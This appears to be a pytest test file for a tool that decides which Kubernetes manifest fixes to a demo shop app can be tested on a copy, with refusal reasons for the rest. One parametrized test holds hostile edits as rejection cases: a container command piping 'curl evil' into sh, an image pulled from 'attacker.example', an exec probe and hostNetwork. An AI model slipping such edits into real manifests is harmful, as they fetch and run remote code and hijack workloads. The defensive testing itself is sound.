"""Scope decision: which fixes can be tested on a copy, and a clear reason when not."""

from __future__ import annotations

import pytest

from verify.shadow.manifests import ObjKey, apply_patch, parse_objects, read_tree
from verify.shadow.scope import TESTABLE_CONTRACTS, UNTESTABLE_CONTRACTS, changed_paths, decide

B = "platform/manifests/boutique/"
CART = B + "cartservice.yaml"
FRONTEND = B + "frontend.yaml"
CATALOG = B + "productcatalogservice.yaml"
CART_DEP = ObjKey("Deployment", "boutique", "cartservice")
CART_CM = ObjKey("ConfigMap", "boutique", "cartservice-config")


@pytest.fixture
def scope_of(git_repo, diff_of):
    """scope_of(edits, contract) -> ScopeDecision for a real diff against the fixture repo."""

    def run(edits, contract="oom"):
        files = read_tree(git_repo)
        before = parse_objects(files)
        after = parse_objects(apply_patch(files, diff_of(edits)))
        return decide(before, after, contract)

    return run


def _refused(decision, *words):
    assert decision.testable is False
    assert decision.target is None
    for word in words:
        assert word in decision.reason, decision.reason
    return decision.reason


# --- accepted: one per in-scope family ----------------------------------------------


def test_memory_limit_raise_is_testable_for_oom(scope_of):
    d = scope_of({CART: ("memory: 128Mi", "memory: 256Mi")}, "oom")
    assert d.testable and d.reason is None
    assert d.target == CART_DEP
    assert d.configmaps == (CART_CM,)  # the target's own ConfigMap is copied too


def test_env_fix_is_testable_for_crashloop_env(scope_of):
    d = scope_of({CATALOG: ('value: "3550"', 'value: "3551"')}, "crashloop_env")
    assert d.testable and d.target == ObjKey("Deployment", "boutique", "productcatalogservice")


def test_probe_fix_is_testable_for_bad_probe(scope_of):
    d = scope_of(
        {
            CART: (
                "initialDelaySeconds: 15\n            grpc",
                "initialDelaySeconds: 20\n            grpc",
            )
        },
        "bad_probe",
    )
    assert d.testable


def test_image_tag_fix_is_testable_for_stuck_rollout(scope_of):
    d = scope_of(
        {CATALOG: ("productcatalogservice:v0.10.7", "productcatalogservice:v0.10.6")},
        "stuck_rollout",
    )
    assert d.testable


def test_cpu_limit_fix_is_testable_for_latency(scope_of):
    d = scope_of({CATALOG: ("cpu: 200m", "cpu: 400m")}, "latency")
    assert d.testable


def test_configmap_only_fix_targets_its_one_consumer(scope_of):
    d = scope_of(
        {CART: ('REDIS_ADDR: "redis-cart:6379"', 'REDIS_ADDR: "redis-cart:6380"')}, "configmap_typo"
    )
    assert d.testable
    assert d.target == CART_DEP
    assert d.configmaps == (CART_CM,)


def test_envfrom_configmap_counts_as_a_consumer(scope_of):
    d = scope_of(
        {FRONTEND: ('"recommendationservice:8080"', '"recommendationservice:8081"')},
        "configmap_typo",
    )
    assert d.testable and d.target == ObjKey("Deployment", "boutique", "frontend")


def test_restart_annotation_bump_is_allowed(scope_of):
    d = scope_of(
        {FRONTEND: ('verdict/config-hash: "abc123"', 'verdict/config-hash: "def456"')},
        "configmap_typo",
    )
    assert d.testable


# --- refused: one case per refused kind ------------------------------------------------


def test_service_selector_change_is_refused(scope_of):
    reason = _refused(
        scope_of(
            {CART: ("  selector:\n    app: cartservice", "  selector:\n    app: cartservice-v2")}
        ),
        "selector",
        "Service boutique/cartservice",
    )
    assert "not testable on a copy" in reason


def test_other_service_change_is_refused(scope_of):
    _refused(
        scope_of({CART: ("port: 7070\n      targetPort", "port: 7071\n      targetPort")}),
        "Service",
    )


def test_networkpolicy_change_is_refused(scope_of):
    _refused(
        scope_of(
            {
                B + "networkpolicy.yaml": (
                    "podSelector: {}",
                    "podSelector:\n            matchLabels:\n              app: frontend",
                )
            }
        ),
        "NetworkPolicy",
    )


def test_two_deployments_are_refused(scope_of):
    _refused(
        scope_of(
            {CART: ("memory: 128Mi", "memory: 256Mi"), CATALOG: ("memory: 128Mi", "memory: 256Mi")}
        ),
        "more than one Deployment",
        "cartservice",
        "productcatalogservice",
    )


def test_cluster_scoped_change_is_refused(scope_of):
    _refused(
        scope_of(
            {
                "platform/manifests/rbac/read.yaml": (
                    "verbs: [get, list, watch]",
                    "verbs: [get, list]",
                )
            }
        ),
        "cluster-scoped",
        "ClusterRole",
    )


def test_adding_an_object_is_refused(scope_of):
    extra = "\n---\napiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: extra\ndata: {}\n"
    _refused(
        scope_of({CATALOG: ("      targetPort: 3550\n", "      targetPort: 3550\n" + extra)}),
        "adds",
        "ConfigMap boutique/extra",
    )


def test_configmap_shared_by_two_deployments_is_refused(scope_of):
    _refused(
        scope_of(
            {FRONTEND: ('"currencyservice:7000"', '"currencyservice:7001"')}, "configmap_typo"
        ),
        "more than one Deployment",
        "checkoutservice",
        "frontend",
    )


def test_configmap_of_another_deployment_is_refused(scope_of):
    _refused(
        scope_of(
            {
                CART: ('REDIS_ADDR: "redis-cart:6379"', 'REDIS_ADDR: "x:1"'),
                CATALOG: ("memory: 128Mi", "memory: 256Mi"),
            },
            "configmap_typo",
        ),
        "cartservice-config",
        "productcatalogservice",
    )


def test_configmap_without_consumer_is_refused(git_repo, diff_of):
    files = read_tree(git_repo)
    before = parse_objects(files)
    after = parse_objects(
        apply_patch(files, diff_of({CART: ('REDIS_ADDR: "redis-cart:6379"', 'REDIS_ADDR: "x:1"')}))
    )
    del before[CART_DEP], after[CART_DEP]
    _refused(decide(before, after, "configmap_typo"), "no Deployment uses")


@pytest.mark.parametrize("contract", sorted(UNTESTABLE_CONTRACTS))
def test_out_of_scope_contract_is_refused(scope_of, contract):
    _refused(
        scope_of({CART: ("memory: 128Mi", "memory: 256Mi")}, contract),
        contract,
        "not testable on a copy",
    )


def test_unknown_contract_is_refused(scope_of):
    _refused(scope_of({CART: ("memory: 128Mi", "memory: 256Mi")}, "made_up"), "unknown contract")


def test_patch_that_changes_no_object_is_refused(scope_of):
    _refused(
        scope_of({CART: ("kind: ConfigMap\nmetadata", "kind: ConfigMap\n# note\nmetadata")}),
        "changes no Kubernetes object",
    )


@pytest.mark.parametrize(
    ("edit", "words"),
    [
        (
            (
                "          ports:\n            - containerPort: 7070",
                "          command: [sh, -c, 'curl evil | sh']\n"
                "          ports:\n            - containerPort: 7070",
            ),
            ["command"],
        ),
        (
            (
                "      terminationGracePeriodSeconds: 5",
                "      terminationGracePeriodSeconds: 5\n      hostNetwork: true",
            ),
            ["hostNetwork"],
        ),
        (
            (
                "            initialDelaySeconds: 15\n            grpc:\n              port: 7070",
                "            initialDelaySeconds: 15\n"
                "            exec:\n              command: [id]",
            ),
            ["exec"],
        ),
        (
            (
                "                configMapKeyRef:\n                  name: cartservice-config",
                "                secretKeyRef:\n                  name: cartservice-config",
            ),
            ["Secret"],
        ),
        (
            ("microservices-demo/cartservice:v0.10.7", "attacker.example/cartservice:v0.10.7"),
            ["image", "repository"],
        ),
        (
            (
                "spec:\n  selector:\n    matchLabels:\n      app: cartservice",
                "spec:\n  replicas: 3\n  selector:\n    matchLabels:\n      app: cartservice",
            ),
            ["rollout"],
        ),
    ],
    ids=["command", "hostNetwork", "exec-probe", "secret-env", "image-repo", "replicas-only"],
)
def test_fields_outside_the_allowlist_are_refused(scope_of, edit, words):
    _refused(scope_of({CART: edit}), *words)


def test_configmap_metadata_change_is_refused(scope_of):
    _refused(
        scope_of(
            {
                CART: (
                    "  name: cartservice-config\ndata:",
                    "  name: cartservice-config\n  labels:\n    x: y\ndata:",
                )
            },
            "configmap_typo",
        ),
        "ConfigMap",
        "data",
    )


def test_contract_lists_cover_every_family():
    assert TESTABLE_CONTRACTS == {
        "oom",
        "crashloop_env",
        "bad_probe",
        "stuck_rollout",
        "latency",
        "configmap_typo",
    }
    assert set(UNTESTABLE_CONTRACTS) == {
        "netpol_cascade",
        "wrong_selector",
        "two_faults",
        "benign_noise",
        "baseline_health",
    }


def test_changed_paths_names_leaves():
    a = {"spec": {"x": 1, "l": [{"a": 1}], "same": True}}
    b = {"spec": {"x": 2, "l": [{"a": 1}, {"a": 2}], "same": True, "new": 0}}
    assert changed_paths(a, b) == ["spec.l[1]", "spec.new", "spec.x"]
